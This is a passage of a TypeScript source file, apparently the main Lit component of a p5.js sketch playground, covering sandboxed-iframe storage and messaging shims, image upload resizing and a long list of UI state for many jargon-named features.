/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */
/* tslint:disable */
import {html, LitElement, svg} from 'lit';
import {customElement, query, state} from 'lit/decorators.js';
import DOMPurify from 'dompurify';
import hljs from 'highlight.js';
import {classMap} from 'lit/directives/class-map.js';
import {Marked} from 'marked';
import {markedHighlight} from 'marked-highlight';
import {
  ImageAttachment,
  optimizeSketchAutomatically,
  parseImageDataUrl,
} from './lib/autoOptimizer';
import {
  parseSketchParameters,
  updateSketchParameter,
} from './lib/sketchOptimizer';
import {
  evaluateSketchGuardSpine,
  GLASS_BOX_RULES,
  GlassBoxVerdict,
  VaaraReceipt,
} from './lib/governanceGate';
import {SeqlockTelemetryBridge} from './lib/seqlockBridge';
import {
  buildRoutingPlan,
  DEFAULT_PROVIDERS,
  EnsembleMode,
  HardwareCapabilities,
  probeBrowserHardwareCapabilities,
  ProviderDescriptor,
} from './lib/modelRouter';
import {
  getCartridgeById,
  POCKET_KNIFE_CARTRIDGES,
  PocketKnifeCartridge,
} from './lib/cartridges';
import {
  buildStandaloneHtmlBundle,
  GenerativeArtPreset,
  PINNED_P5_CDN_URL,
  PRESET_SKETCH_GALLERY,
} from './lib/exportBundle';
import {
  buildParadigmMathRuntimeScript,
  FORMAL_PAPER_PRIMITIVES,
  FormalPaperPrimitive,
  MATH_SLAB_LAYERS,
  MathSlabLayerId,
  MathSlabSelfCheck,
  runMathSlabProofSuite,
} from './lib/mathSlab';
import {normalizeLocale, t, VeklomLocale} from './lib/i18n';
import {buildWidgetEmbedSnippet} from './lib/veklomWidgetSdk';
import {
  normalizeTelemetryPacket,
  validateExternalEndpointUrl,
} from './lib/enterpriseConnectors';
import {
  CloudWorkspaceRecord,
  deleteUserCloudWorkspace,
  FIREBASE_RESIDENCY,
  listUserCloudWorkspaces,
  saveUserCloudWorkspace,
  signInWithGoogleAccount,
  signOutFirebaseAccount,
  subscribeFirebaseAuth,
} from './lib/firebaseClient';
import type {User as FirebaseUser} from 'firebase/auth';
import {
  CerasAdapterModule,
  CerasTelemetrySummary,
  DEFAULT_CERAS_ADAPTERS,
  evaluateCerasVsLora,
  evaluateSekedGovernor,
  GOLDEN_MEAN_EQUILIBRIUM,
  MlDsaQueueSnapshot,
  SekedEvaluation,
  SekedPrimitives,
} from './lib/sekedGovernor';
import {
  buildExecutiveBriefingMarkdown,
  buildGoldStandardBrochureHtml,
  buildLiveProofDossier,
  FRONTIER_PROMPT_RECIPES,
  FrontierPromptRecipe,
  getManualChapterById,
  getNextTipIndex,
  getPrevTipIndex,
  INTERACTIVE_TIP_STEPS,
  KEYBOARD_SHORTCUTS,
  LiveProofAuditReport,
  MANUAL_CHAPTERS,
  ManualActionId,
  PRESENTATION_DEMO_STEPS,
  runLiveManualProofAudit,
  searchManualChapters,
} from './lib/userManual';
import {safeGetStorage} from './lib/bootResilience';
import {
  buildWindowsHwinfoProtocolScript,
  HwinfoSessionAnalysis,
  MetricComparison,
  PROBOOK_440_G8_BASELINE,
  SYNTHETIC_HWINFO_SELF_TEST_CSV,
} from './lib/hwinfoTelemetry';
import {
  ALLOWED_WEBMCP_SCOPES,
  calculateCommercialQuote,
  CommercialQuoteResult,
  CommercialTier,
  FiveStepDemoEvidence,
  resolveScopedWebMcpTools,
  runFiveStepGovernedDemo,
  ScopedWebMcpLease,
  WebMcpScope,
} from './lib/m2mEconomy';
import {
  CatalogModel,
  CURATED_MODEL_CATALOG,
  DEFAULT_GEMINI_MODEL_ID,
  findCatalogModel,
  formatModelCostLabel,
  FullStackProvenanceReceipt,
  inferProviderFromModelId,
} from './lib/openrouter';
import {
  BrezolinSolvencySnapshot,
  ConstantTimeLutFalsifierReport,
  DualLeaseStatus,
  evaluateBrezolinSolvency,
  evaluateDualLeaseStatus,
  evaluateGreenSarcTrajectory,
  GreenSarcReport,
  OperatingLeaseMode,
  PrefixLockCacheGate,
  PrefixLockCacheSnapshot,
  Rcpt1423VerificationReport,
  Ring3ArenaSnapshot,
  Ring3MonotonicArena,
  runConstantTimeLutFalsifier,
  runRcpt1423VerificationSuite,
  ShadowOverlayManager,
  ShadowOverlayState,
  SpscRingBuffer32,
  SpscRingSnapshot,
} from './lib/rcptSuperpowers';
import {
  CommandFactorySessionView,
  CopilotStructuredVerificationReport,
  ENGINEERING_CLAIMS_BOUNDARY,
  UNIFIED_SESSION_DEFAULT_ID,
  UnifiedSessionRecord,
} from './lib/unifiedSessionContract';
import {
  clampKifsIterations,
  DEFAULT_WEBGLU_CONFIG,
  WebGluConfig,
  WebGluRendererController,
  WebGluRuntimeStats,
} from './lib/webgluEngine';

/** Markdown formatting function with syntax highlighting */
export const marked = new Marked(
  markedHighlight({
    async: true,
    emptyLangClass: 'hljs',
    langPrefix: 'hljs language-',
    highlight(code, lang) {
      const language = hljs.getLanguage(lang) ? lang : 'plaintext';
      return hljs.highlight(code, {language}).value;
    },
  }),
);

const ICON_BUSY = html`<svg
  class="rotating"
  xmlns="http://www.w3.org/2000/svg"
  height="18px"
  viewBox="0 -960 960 960"
  width="18px"
  fill="currentColor"
  aria-hidden="true">
  <path
    d="M480-80q-82 0-155-31.5t-127.5-86Q143-252 111.5-325T80-480q0-83 31.5-155.5t86-127Q252-817 325-848.5T480-880q17 0 28.5 11.5T520-840q0 17-11.5 28.5T480-800q-133 0-226.5 93.5T160-480q0 133 93.5 226.5T480-160q133 0 226.5-93.5T800-480q0-17 11.5-28.5T840-520q17 0 28.5 11.5T880-480q0 82-31.5 155t-86 127.5q-54.5 54.5-127 86T480-80Z" />
</svg>`;

const HOST_LS_PREFIX = '__ais_ls_p5js_playground:';
const HOST_SS_PREFIX = '__ais_ss_p5js_playground:';
const MAX_IMAGE_ATTACHMENTS = 4;
const MAX_IMAGE_DIM = 1600;

interface HostTelemetrySnapshot {
  timestampIso: string;
  pid: number;
  nodeVersion: string;
  platform: string;
  cpuCount: number;
  loadAvg1m: number;
  uptimeSec: number;
  eventLoopLagMs: number;
  memory: {
    rssMb: number;
    heapUsedMb: number;
    heapTotalMb: number;
  };
  workspaceRecordCount: number;
  gateAuditCount: number;
  eStopHalted: boolean;
  systemEpoch?: number;
  vaaraReceiptCount?: number;
}

type AuthorityMode = 'studio' | 'watch';
type DraftingGridPreset = 'none' | 'midnight-dots' | 'drafting-green' | 'blueprint-steel';

interface InkStroke {
  color: string;
  points: string;
}

const VEKLOM_INK_SWATCHES = [
  {id: 'cyan', label: 'Cyan', hex: '#22D3EE'},
  {id: 'white', label: 'Chalk', hex: '#FFFFFF'},
  {id: 'gold', label: 'Gold', hex: '#F59E0B'},
  {id: 'mint', label: 'Mint', hex: '#34D399'},
] as const;

interface WorkspaceRecordRow {
  id: string;
  label: string;
  source: 'BigQuery' | 'Snowflake' | 'Redshift' | 'PostgreSQL' | 'LiveApp';
  value: number;
  unit: string;
  updatedAt: string;
}

function readNamespacedStorage(
  storage: Storage | undefined,
  prefix: string,
): Record<string, string> {
  const out: Record<string, string> = {};
  if (!storage) return out;
  try {
    for (let i = 0; i < storage.length; i++) {
      const k = storage.key(i);
      if (k && k.startsWith(prefix)) {
        const val = storage.getItem(k);
        if (val !== null) {
          out[k.slice(prefix.length)] = val;
        }
      }
    }
  } catch (err) {
    console.error('Failed reading host storage snapshot:', err);
  }
  return out;
}

function applyNamespacedStorageOp(
  storage: Storage | undefined,
  prefix: string,
  op: string,
  key?: unknown,
  value?: unknown,
) {
  if (!storage) return;
  try {
    if (
      op === 'set' &&
      typeof key === 'string' &&
      key.length <= 512 &&
      typeof value === 'string' &&
      value.length <= 524288
    ) {
      storage.setItem(prefix + key, value);
    } else if (
      op === 'remove' &&
      typeof key === 'string' &&
      key.length <= 512
    ) {
      storage.removeItem(prefix + key);
    } else if (op === 'clear') {
      const toRemove: string[] = [];
      for (let i = 0; i < storage.length; i++) {
        const k = storage.key(i);
        if (k && k.startsWith(prefix)) toRemove.push(k);
      }
      for (const k of toRemove) storage.removeItem(k);
    }
  } catch (err) {
    console.error('Failed syncing host storage:', err);
  }
}

function handlePreviewStorageMessage(
  event: MessageEvent,
  allowedWindow?: Window | null,
): boolean {
  const data = event.data;
  if (!data || data.__aisHostStorageSync !== true) return false;
  if (allowedWindow !== undefined && event.source !== allowedWindow)
    return false;
  if (event.origin !== 'null' && event.origin !== window.location.origin) {
    return false;
  }
  const target =
    data.area === 'session'
      ? safeGetStorage('session')
      : safeGetStorage('local');
  const prefix = data.area === 'session' ? HOST_SS_PREFIX : HOST_LS_PREFIX;
  applyNamespacedStorageOp(
    target,
    prefix,
    String(data.op || ''),
    data.key,
    data.value,
  );
  return true;
}

function safeJsonForInlineScript(obj: unknown): string {
  return JSON.stringify(obj)
    .replace(/</g, '\\u003c')
    .replace(/>/g, '\\u003e')
    .replace(/&/g, '\\u0026')
    .replace(/\u2028/g, '\\u2028')
    .replace(/\u2029/g, '\\u2029');
}

function buildHostStorageShimScript(): string {
  const initialLs = readNamespacedStorage(
    safeGetStorage('local'),
    HOST_LS_PREFIX,
  );
  const initialSs = readNamespacedStorage(
    safeGetStorage('session'),
    HOST_SS_PREFIX,
  );
  const seedJson = safeJsonForInlineScript({ls: initialLs, ss: initialSs});
  return `<script>(function(){
  var seed = ${seedJson};
  function makeStorage(area, initObj) {
    var map = new Map(Object.entries(initObj || {}));
    function sync(op, key, value) {
      try {
        window.parent.postMessage({ __aisHostStorageSync: true, area: area, op: op, key: key, value: value }, "*");
      } catch (e) {}
    }
    var api = {
      getItem: function(k) { k = String(k); return map.has(k) ? map.get(k) : null; },
      setItem: function(k, v) { k = String(k); v = String(v); map.set(k, v); sync("set", k, v); },
      removeItem: function(k) { k = String(k); if (map.delete(k)) sync("remove", k); },
      clear: function() { map.clear(); sync("clear"); },
      key: function(i) { var keys = Array.from(map.keys()); return (i >= 0 && i < keys.length) ? keys[i] : null; }
    };
    Object.defineProperty(api, "length", { get: function() { return map.size; }, enumerable: false, configurable: true });
    return new Proxy(api, {
      get: function(target, prop) {
        if (prop in target) {
          var v = target[prop];
          return typeof v === "function" ? v.bind(target) : v;
        }
        if (typeof prop === "string" && map.has(prop)) return map.get(prop);
        return undefined;
      },
      set: function(target, prop, value) {
        if (typeof prop === "string" && !(prop in target)) {
          target.setItem(prop, value);
          return true;
        }
        return false;
      },
      deleteProperty: function(target, prop) {
        if (typeof prop === "string" && map.has(prop)) {
          target.removeItem(prop);
          return true;
        }
        return true;
      },
      has: function(target, prop) {
        return (prop in target) || (typeof prop === "string" && map.has(prop));
      },
      ownKeys: function() { return Array.from(map.keys()); },
      getOwnPropertyDescriptor: function(_target, prop) {
        if (typeof prop === "string" && map.has(prop)) {
          return { value: map.get(prop), writable: true, enumerable: true, configurable: true };
        }
        return undefined;
      }
    });
  }
  try {
    var ls = makeStorage("local", seed.ls);
    var ss = makeStorage("session", seed.ss);
    Object.defineProperty(window, "localStorage", { configurable: true, enumerable: true, get: function() { return ls; } });
    Object.defineProperty(window, "sessionStorage", { configurable: true, enumerable: true, get: function() { return ss; } });
  } catch (e) {}
  try {
    var cookieJar = "";
    Object.defineProperty(document, "cookie", {
      configurable: true,
      enumerable: true,
      get: function() { return cookieJar; },
      set: function(v) { cookieJar = String(v || "").split(";")[0]; }
    });
  } catch (e) {}
})();<\/script>`;
}

/**
 * Governed capability bridge injected into the sandboxed iframe.
 * Sketches never receive ambient network egress or secrets; every backend call
 * crosses this explicit postMessage capability channel validated by the host.
 */
function buildEnterpriseBridgeScript(): string {
  return `<script>(function(){
  var pending = new Map();
  var seq = 1;
  window.addEventListener('message', function(ev) {
    var d = ev.data;
    if (!d || d.__aisBridgeRes !== true) return;
    var entry = pending.get(d.reqId);
    if (!entry) return;
    pending.delete(d.reqId);
    if (d.error) entry.reject(new Error(d.error));
    else entry.resolve(d.payload);
  });
  function invoke(action, params) {
    return new Promise(function(resolve, reject) {
      var reqId = 'br-' + (seq++) + '-' + Date.now();
      pending.set(reqId, { resolve: resolve, reject: reject });
      try {
        window.parent.postMessage({ __aisBridgeReq: true, reqId: reqId, action: action, params: params || {} }, '*');
      } catch (err) {
        pending.delete(reqId);
        reject(err);
      }
      setTimeout(function() {
        if (pending.has(reqId)) {
          pending.delete(reqId);
          reject(new Error('Bridge request timed out'));
        }
      }, 6000);
    });
  }
  window.__ENTERPRISE_BRIDGE__ = Object.freeze({
    getTelemetry: function() { return invoke('getTelemetry'); },
    getHardwareCaps: function() { return invoke('getHardwareCaps'); },
    queryConnector: function(connectorId, opts) {
      return invoke('queryConnector', { connectorId: connectorId, limit: opts && opts.limit ? opts.limit : 12 });
    },
    crud: function(op, payload) {
      return invoke('crud', { op: op, payload: payload });
    },
    getSekedState: function() {
      return invoke('getSekedState');
    },
    evaluateSeked: function(payload) {
      return invoke('evaluateSeked', payload || {});
    },
    getHwinfoReport: function() {
      return invoke('getHwinfoReport');
    }
  });
})();<\/script>`;
}

function triggerFileDownload(dataUrlOrBlobUrl: string, filename: string, revoke = false) {
  const link = document.createElement('a');
  link.href = dataUrlOrBlobUrl;
  link.download = filename;
  document.body.appendChild(link);
  link.click();
  document.body.removeChild(link);
  if (revoke) {
    setTimeout(() => URL.revokeObjectURL(dataUrlOrBlobUrl), 5000);
  }
}

async function readImageFileOptimized(file: File): Promise<ImageAttachment | null> {
  if (!file.type.startsWith('image/')) return null;

  const rawDataUrl = await new Promise<string>((resolve, reject) => {
    const reader = new FileReader();
    reader.onload = () => resolve(String(reader.result || ''));
    reader.onerror = () => reject(new Error('Failed to read image file'));
    reader.readAsDataURL(file);
  });

  const finalDataUrl = await new Promise<string>((resolve) => {
    const img = new Image();
    img.onload = () => {
      const {naturalWidth: w, naturalHeight: h} = img;
      if (w <= MAX_IMAGE_DIM && h <= MAX_IMAGE_DIM) {
        resolve(rawDataUrl);
        return;
      }
      const scale = MAX_IMAGE_DIM / Math.max(w, h);
      const canvas = document.createElement('canvas');
      canvas.width = Math.max(1, Math.round(w * scale));
      canvas.height = Math.max(1, Math.round(h * scale));
      const ctx = canvas.getContext('2d');
      if (!ctx) {
        resolve(rawDataUrl);
        return;
      }
      ctx.drawImage(img, 0, 0, canvas.width, canvas.height);
      const outMime = file.type === 'image/png' ? 'image/png' : 'image/jpeg';
      resolve(canvas.toDataURL(outMime, 0.9));
    };
    img.onerror = () => resolve(rawDataUrl);
    img.src = rawDataUrl;
  });

  const parsed = parseImageDataUrl(finalDataUrl, file.type);
  if (!parsed) return null;

  return {
    id: `img-${Date.now()}-${Math.random().toString(36).slice(2, 7)}`,
    name: file.name || 'image.png',
    mimeType: parsed.mimeType,
    dataUrl: finalDataUrl,
    base64Data: parsed.base64Data,
  };
}

export enum ChatState {
  IDLE,
  GENERATING,
  THINKING,
  CODING,
}

enum SidebarTab {
  CHAT,
  CODE,
}

type DrawerTab = 'cartridges' | 'proofslab' | 'routing' | 'backends' | 'glassbox' | 'superpowers';

export enum ChatRole {
  USER,
  ASSISTANT,
  SYSTEM,
}

@customElement('gdm-playground')
export class Playground extends LitElement {
  @query('#anchor') anchor?: HTMLElement;
  @query('#imageFileInput') imageFileInput?: HTMLInputElement;
  @query('#messageInput') messageInputEl?: HTMLTextAreaElement;

  private readonly codeSyntax = document.createElement('div');

  @state() chatState = ChatState.IDLE;
  @state() isRunning = true;
  @state() selectedTab = SidebarTab.CHAT;
  @state() selectedPresetId = '';
  @state() inputMessage = '';
  @state() pendingImages: ImageAttachment[] = [];
  @state() isDraggingFiles = false;
  @state() code = '';
  @state() messages: HTMLElement[] = [];
  @state() codeHasChanged = true;
  @state() codeNeedsReload = false;

  // On-demand Pocket-Knife Drawer & Capture state (hidden by default)
  @state() showPocketKnife = false;
  @state() activeDrawerTab: DrawerTab = 'cartridges';
  @state() activeCartridgeId = 'generative-video-studio';
  @state() isRecording = false;
  @state() recordingSeconds = 0;
  @state() captureNotice = '';

  // Live Runtime, Model Router, Backend & Glass-Box Governance State (real measured values)
  @state() liveFps = 0;
  @state() liveFrameMs = 0;
  @state() eStopHalted = false;
  @state() gateVerdict: GlassBoxVerdict = evaluateSketchGuardSpine('');
  @state() adversarialProbeResult: GlassBoxVerdict | null = null;
  @state() ensembleMode: EnsembleMode = 'builder-only';
  @state() selectedProviderId: ProviderDescriptor['id'] = 'gemini';
  @state() providers: ProviderDescriptor[] = DEFAULT_PROVIDERS;
  @state() hardwareCaps: HardwareCapabilities | null = null;
  @state() hostTelemetry: HostTelemetrySnapshot | null = null;
  @state() workspaceRecords: WorkspaceRecordRow[] = [];
  @state() newRecLabel = '';
  @state() newRecSource: WorkspaceRecordRow['source'] = 'BigQuery';
  @state() newRecValue = '88.5';
  @state() newRecUnit = '%';
  @state() backendStatusMsg = '';
  @state() slabLayerFilter: MathSlabLayerId | 'all' = 'all';
  @state() slabSearchQuery = '';
  @state() slabChecks: MathSlabSelfCheck[] = [];
  @state() slabRunning = false;

  // Veklom v5 Progressive-Disclosure State (zero clutter on native screen until invoked)
  @state() authorityMode: AuthorityMode = 'studio';
  @state() draftingGrid: DraftingGridPreset = 'none';
  @state() inkMode = false;
  @state() inkColor = '#22D3EE';
  @state() inkStrokes: InkStroke[] = [];
  @state() stageMenuOpen = false;
  @state() stageMenuX = 0;
  @state() stageMenuY = 0;
  @state() systemEpoch = 2;
  @state() vaaraReceipts: VaaraReceipt[] = [];
  @state() vaaraChainStatus = '';
  @state() epochProbeMessage = '';
  @state() seqlockBurstReport = '';
  @state() leaseRunning = false;
  @state() leaseElapsedSec = 0;

  // Enterprise Handover Pillar State (PWA, Bilingual en-CA/fr-CA, Embed SDK, Live Feeds, Cloud Workspaces, Sentinel SIEM)
  @state() locale: VeklomLocale = 'en-CA';
  @state() embedMode = false;
  @state() isOnline = typeof navigator !== 'undefined' ? navigator.onLine : true;
  @state() pwaInstalled = false;
  @state() isIOSDevice = false;
  @state() showIOSInstallGuide = false;
  @state() hasInstallPrompt = false;
  @state() liveFeedConnected = false;
  @state() liveFeedUrl = '';
  @state() liveFeedStatus = 'Idle · Connect Server SSE, wss://, or HTTPS REST';
  @state() liveFeedSampleCount = 0;
  @state() sentinelWebhookUrl = '';
  @state() sentinelStatusMsg = '';
  @state() firebaseUser: FirebaseUser | null = null;
  @state() cloudWorkspaces: CloudWorkspaceRecord[] = [];
  @state() cloudTitleInput = '';
  @state() cloudStatusMsg = '';

  // Seked 100K Deterministic Governor, CERAS Non-Linear Adapters & ML-DSA Async Deli Queue
  @state() sekedEval: SekedEvaluation = evaluateSekedGovernor(GOLDEN_MEAN_EQUILIBRIUM);
  @state() cerasAdapters: CerasAdapterModule[] = DEFAULT_CERAS_ADAPTERS.map((a) => ({...a}));
  @state() cerasSummary: CerasTelemetrySummary = evaluateCerasVsLora(DEFAULT_CERAS_ADAPTERS, 32);
  @state() mlDsaQueue: MlDsaQueueSnapshot | null = null;
  @state() sekedNotice = '';

  // HP ProBook 440 G8 HWiNFO Sensors-Only CSV Analyzer State
  @state() hwinfoReport: HwinfoSessionAnalysis | null = null;
  @state() hwinfoStatusMsg = '';
  @state() hwinfoBusy = false;

  // Interactive User Manual & Toggleable System-Wide Tips Overlay (OFF by default for calm studio)
  @state() showManual = false;
  @state() activeManualChapterId = 'overview';
  @state() manualSearchQuery = '';
  @state() tipsEnabled = false;
  @state() activeTipIndex = 0;
  @state() manualProofAudit: LiveProofAuditReport | null = null;
  @state() manualProofRunning = false;

  // 3-Level Pocket Knife Presentation (Simple | Advanced | Evidence), 5-Step Demo, JIT WebMCP & Investor Edition (?edition=investor)
  @state() pocketKnifeLevel: 'simple' | 'advanced' | 'evidence' = 'simple';
  @state() fiveStepEvidence: FiveStepDemoEvidence | null = null;
  @state() fiveStepBusy = false;
  @state() webMcpScope: WebMcpScope = 'observer';
  @state() webMcpLease: ScopedWebMcpLease | null = null;
  @state() investorEdition = false;
  @state() showInvestorPitch = false;
  @state() investorQuoteTier: CommercialTier = 'enterprise-site';
  @state() investorQuoteSeats = 25;
  @state() investorPledgePct = 1.5;
  @state() investorQuoteResult: CommercialQuoteResult | null = null;
  @state() investorPaymentRails: {
    stripe: boolean;
    azureMarketplace: boolean;
    m2mWebhook: boolean;
  } | null = null;
  @state() investorQuoteBusy = false;

  // OpenRouter Model Switcher, Two-Tier Provenance & Selective Escalation State
  @state() selectedModelId = DEFAULT_GEMINI_MODEL_ID;
  @state() modelCatalog: CatalogModel[] = [...CURATED_MODEL_CATALOG];
  @state() openRouterConfigured = false;
  @state() openRouterCatalogBusy = false;
  @state() modelFilterQuery = '';
  @state() modelProviderFilter: 'all' | 'gemini' | 'openrouter' = 'all';
  @state() autoEscalateEnabled = true;
  @state() latestProvenanceReceipt: FullStackProvenanceReceipt | null = null;

  // WebGLU (WebGPU / WebGL2 SDF Hyper-Fold + Gradient TAA) Stage State
  @state() webgluActive = false;
  @state() webgluConfig: WebGluConfig = {...DEFAULT_WEBGLU_CONFIG};
  @state() webgluStats: WebGluRuntimeStats = {
    backend: 'webgl2',
    rendererLabel: 'Standby',
    isSoftwareGl: false,
    fps: 0,
    frameMs: 0,
    kifsIterations: DEFAULT_WEBGLU_CONFIG.kifsIterations,
    raymarchSteps: 64,
    pixelRatio: 1,
    framesRendered: 0,
  };

  // Next-Gen VE LAB Superpowers State (RCPT-1423 v2, RCPT-1426 64KB Arena, Green SARC, Brezolin HEPOE, Shadow Overlay)
  @state() rcpt1423Report: Rcpt1423VerificationReport = runRcpt1423VerificationSuite();
  @state() rcpt1423Busy = false;
  @state() ring3ArenaSnap: Ring3ArenaSnapshot = new Ring3MonotonicArena().getSnapshot();
  @state() greenSarcSteps = 16;
  @state() greenSarcExpectedDepth = 12;
  @state() greenSarcReport: GreenSarcReport = evaluateGreenSarcTrajectory({
    trajectorySteps: 16,
    expectedDepth: 12,
  });
  @state() brezolinElapsedSec = 420;
  @state() brezolinOmega = 0.18;
  @state() brezolinTick = 1;
  @state() brezolinSnap: BrezolinSolvencySnapshot = evaluateBrezolinSolvency({
    elapsedSec: 420,
    omegaFriction: 0.18,
    monotonicTick: 1,
  });
  @state() shadowOverlayState: ShadowOverlayState = new ShadowOverlayManager().getState();
  @state() superpowersNotice = '';

  // VEKLOM-UNIFIED-SESSION-001 Shared Intent & Evidence Contract + v5 Superpowers
  @state() unifiedSession: UnifiedSessionRecord | null = null;
  @state() unifiedCommandFactoryView: CommandFactorySessionView | null = null;
  @state() unifiedCopilotReport: CopilotStructuredVerificationReport | null = null;
  @state() unifiedBusy = false;
  @state() unifiedNotice = '';
  @state() spscRingSnap: SpscRingSnapshot = new SpscRingBuffer32().getSnapshot();
  @state() lutFalsifierReport: ConstantTimeLutFalsifierReport = runConstantTimeLutFalsifier();
  @state() prefixLockSnap: PrefixLockCacheSnapshot = new PrefixLockCacheGate().getSnapshot();
  @state() dualLeaseStatus: DualLeaseStatus = evaluateDualLeaseStatus('studio-120m', 0);

  private readonly localRing3Arena = new Ring3MonotonicArena();
  private readonly localShadowOverlay = new ShadowOverlayManager();
  private readonly localSpscRing32 = new SpscRingBuffer32();
  private readonly localPrefixLockGate = new PrefixLockCacheGate();
  private webgluController: WebGluRendererController | null = null;
  private webgluResizeObserver: ResizeObserver | null = null;

  private deferredInstallPrompt: (Event & {
    prompt: () => Promise<void>;
    userChoice: Promise<{outcome: 'accepted' | 'dismissed'}>;
  }) | null = null;
  private liveEventSource: EventSource | null = null;
  private liveWebSocket: WebSocket | null = null;
  private unsubscribeFirebaseAuth: (() => void) | null = null;
  private readonly seqlock = new SeqlockTelemetryBridge();
  private activeInkPoints: Array<[number, number]> | null = null;
  private leaseTimerId: number | null = null;
  private defaultCode = '';
  private sessionImages: string[] = [];
  private readonly previewFrame: HTMLIFrameElement = document.createElement('iframe');
  private lastError = '';
  private recordTimerId: number | null = null;
  private captureToastTimer: number | null = null;
  private sliderReloadTimer: number | null = null;

  sendMessageHandler?: CallableFunction;
  resetHandler?: CallableFunction;

  constructor() {
    super();
    this.previewFrame.classList.add('preview-iframe');
    this.previewFrame.setAttribute('title', 'p5.js live sketch preview');
    this.previewFrame.setAttribute('allowTransparency', 'true');
    this.previewFrame.setAttribute(
      'sandbox',
      'allow-scripts allow-forms allow-modals',
    );
    this.codeSyntax.classList.add('code-syntax');

    window.addEventListener(
      'message',
      (msg) => {
        if (msg.source !== this.previewFrame.contentWindow) return;
        if (handlePreviewStorageMessage(msg, this.previewFrame.contentWindow)) {
          return;
        }
        const data = msg.data;
        if (data && typeof data === 'object') {
          if (data.__aisContextMenu === true) {
            const rect = this.previewFrame.getBoundingClientRect();
            const relX = Number(data.x || 0);
            const relY = Number(data.y || 0);
            this.openStageContextMenu(rect.left + relX, rect.top + relY);
            return;
          }
          if (data.__aisRuntimeMetrics === true) {
            const fps = Number(data.fps);
            const frameMs = Number(data.frameMs);
            if (Number.isFinite(fps) && Number.isFinite(frameMs)) {
              const nowNs = BigInt(Date.now()) * 1_000_000n;
              this.seqlock.publish({
                timestampNs: nowNs,
                fps,
                frameMs,
                heapUsedMb: this.hostTelemetry?.memory.heapUsedMb ?? 0,
                rssMb: this.hostTelemetry?.memory.rssMb ?? 0,
                eventLoopLagMs: this.hostTelemetry?.eventLoopLagMs ?? 0,
                systemEpoch: this.systemEpoch,
                packetCount: this.seqlock.getStats().writes + 1,
              });
            }
            if (this.showPocketKnife) {
              if (Number.isFinite(fps)) this.liveFps = Number(fps.toFixed(1));
              if (Number.isFinite(frameMs)) this.liveFrameMs = Number(frameMs.toFixed(2));
            }
            return;
          }
          if (data.__aisBridgeReq === true && typeof data.reqId === 'string') {
            this.handleIframeBridgeRequest(data.reqId, String(data.action || ''), data.params || {});
            return;
          }
          if (data.__aisCanvasSnapshot === true && typeof data.dataUrl === 'string') {
            triggerFileDownload(data.dataUrl, `p5-sketch-${Date.now()}.png`);
            this.showCaptureToast('Saved high-resolution PNG');
            return;
          }
          if (data.__aisCanvasRecording === true && typeof data.dataUrl === 'string') {
            this.stopRecordTimer();
            this.isRecording = false;
            triggerFileDownload(data.dataUrl, `p5-recording-${Date.now()}.webm`);
            this.showCaptureToast(
              `Saved recording (${Math.max(1, Math.round(data.durationSec || 1))}s)`,
            );
            return;
          }
          if (data.__aisCanvasError === true && typeof data.message === 'string') {
            this.stopRecordTimer();
            this.isRecording = false;
            this.showCaptureToast(data.message);
            return;
          }
        }
        if (typeof data === 'string') {
          try {
            const parsed = JSON.parse(data);
            if (parsed?.message) {
              this.runtimeErrorHandler(parsed.message);
            }
          } catch (e) {
            console.error(e);
          }
        }
      },
      false,
    );
  }

  connectedCallback() {
    super.connectedCallback();
    window.addEventListener('pointerdown', this.handleGlobalPointerDown);
    window.addEventListener('keydown', this.handleGlobalKeyDown);
    window.addEventListener('beforeinstallprompt', this.handleBeforeInstallPrompt);
    window.addEventListener('appinstalled', this.handleAppInstalled);
    window.addEventListener('online', this.handleOnlineChange);
    window.addEventListener('offline', this.handleOnlineChange);
    window.addEventListener('message', this.handleEmbedParentMessage);

    // Detect standalone PWA & iOS Safari
    this.pwaInstalled =
      window.matchMedia?.('(display-mode: standalone)').matches ||
      (window.navigator as unknown as {standalone?: boolean}).standalone === true;
    this.isIOSDevice = /iphone|ipad|ipod/i.test(window.navigator.userAgent);

    // Hydrate saved locale, tips overlay preference, and active OpenRouter/Gemini model selection
    try {
      const savedLoc = localStorage.getItem('veklom_locale');
      if (savedLoc) this.locale = normalizeLocale(savedLoc);
      if (localStorage.getItem('veklom_tips_enabled') === 'true') {
        this.tipsEnabled = true;
      }
      const savedModel = localStorage.getItem('veklom_selected_model');
      if (savedModel && savedModel.trim()) {
        this.selectedModelId = savedModel.trim();
        this.selectedProviderId = inferProviderFromModelId(this.selectedModelId);
      }
    } catch {
      // ignore storage failure
    }

    // Apply <veklom-agent-box> embed URL parameters (?embed=1&cartridge=...&grid=...&mode=...&locale=...)
    const qs = new URLSearchParams(window.location.search);
    if (qs.get('embed') === '1') {
      this.embedMode = true;
    }
    if (qs.get('edition') === 'investor') {
      this.investorEdition = true;
    }
    const qsLocale = qs.get('locale');
    if (qsLocale) this.locale = normalizeLocale(qsLocale);
    const qsGrid = qs.get('grid');
    if (
      qsGrid === 'none' ||
      qsGrid === 'midnight-dots' ||
      qsGrid === 'drafting-green' ||
      qsGrid === 'blueprint-steel'
    ) {
      this.draftingGrid = qsGrid;
    }
    const qsMode = qs.get('mode');
    if (qsMode === 'watch' || qsMode === 'studio') {
      this.authorityMode = qsMode;
    }
    const qsCartridge = qs.get('cartridge');
    if (qsCartridge) {
      const found = getCartridgeById(qsCartridge);
      if (found) {
        setTimeout(() => void this.mountCartridge(found), 0);
      }
    }

    // Subscribe to Firebase Authentication (Auth Readiness Gate)
    this.unsubscribeFirebaseAuth = subscribeFirebaseAuth((user) => {
      this.firebaseUser = user;
      if (user) {
        void this.refreshCloudWorkspaces();
      } else {
        this.cloudWorkspaces = [];
      }
    });

    void this.bootstrapEnterpriseRuntime();
  }

  disconnectedCallback() {
    super.disconnectedCallback();
    window.removeEventListener('pointerdown', this.handleGlobalPointerDown);
    window.removeEventListener('keydown', this.handleGlobalKeyDown);
    window.removeEventListener('beforeinstallprompt', this.handleBeforeInstallPrompt);
    window.removeEventListener('appinstalled', this.handleAppInstalled);
    window.removeEventListener('online', this.handleOnlineChange);
    window.removeEventListener('offline', this.handleOnlineChange);
    window.removeEventListener('message', this.handleEmbedParentMessage);
    this.disconnectLiveFeed();
    if (this.unsubscribeFirebaseAuth) {
      this.unsubscribeFirebaseAuth();
      this.unsubscribeFirebaseAuth = null;
    }
    this.teardownWebGluEngine();
    this.stopLeaseTimer();
  }

  private readonly handleBeforeInstallPrompt = (e: Event) => {
    e.preventDefault();
    this.deferredInstallPrompt = e as typeof this.deferredInstallPrompt;
    this.hasInstallPrompt = true;
  };

  private readonly handleAppInstalled = () => {
